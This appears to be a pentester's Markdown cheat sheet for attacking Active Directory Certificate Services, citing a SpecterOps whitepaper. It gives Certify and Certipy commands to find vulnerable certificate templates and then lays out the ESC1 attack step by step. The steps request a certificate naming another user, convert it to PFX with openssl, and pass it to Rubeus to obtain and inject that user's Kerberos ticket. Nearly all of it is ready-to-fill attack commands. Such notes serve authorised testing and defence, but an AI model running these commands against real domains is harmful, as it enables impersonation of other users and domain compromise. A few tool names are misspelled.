https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf

# Enumeration

## Certify 

https://github.com/GhostPack/Certify

* Enumerate certificate authorities

```
certify.exe cas
```

* Enumerate vulnerable templates

```
certify.exe find /vulnerable
```

## Ceritpy

```
certipy find -u <username> -p <password> -dc-ip <ip> 
```

# ESC1 Attack

* CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT flag is enabled
* Client Authentication EKU
* Grants domain users enrollment rights

* Any domain user can request a certificate from the template, for any other domain user and then use it for authentication. 

## Certify 

```
Certify.exe request /ca:<FQDN of certificate authority> /template:<vulnerable template> /altname:<user to compromise>
```

## Certipy

```
certipy req -username <username> -password <password> -ca <certificate authority> -target <DNS hostname of CA> -template <template name> -upn <user to compromise> -dns <DNS server>
```

## Convert certificate to pfx (Certify.exe)

* Copy the  `-----BEGIN RSA PRIVATE KEY----- ... -----END CERTIFICATE-----` section to a file on Linux/macOS, and run the openssl command to convert it to a .pfx. When prompted, don't enter a password:

```
openssl pkcs12 -in cert.pem -keyex -CSP "Microsoft Enhanced Cryptographic Provider v1.0" -export -out cert.pfx
cat cert.pfx | base64 -w 0
```

## Use certificate to request a TGT

```
Rubeus.exe asktgt /user:<username> /certficate:<location of .pfx> /nowrap /ptt
Rubeus.exe asktgt /user:<username> /certificate:<base64 hash of certificate> /nowrap /ptt
```



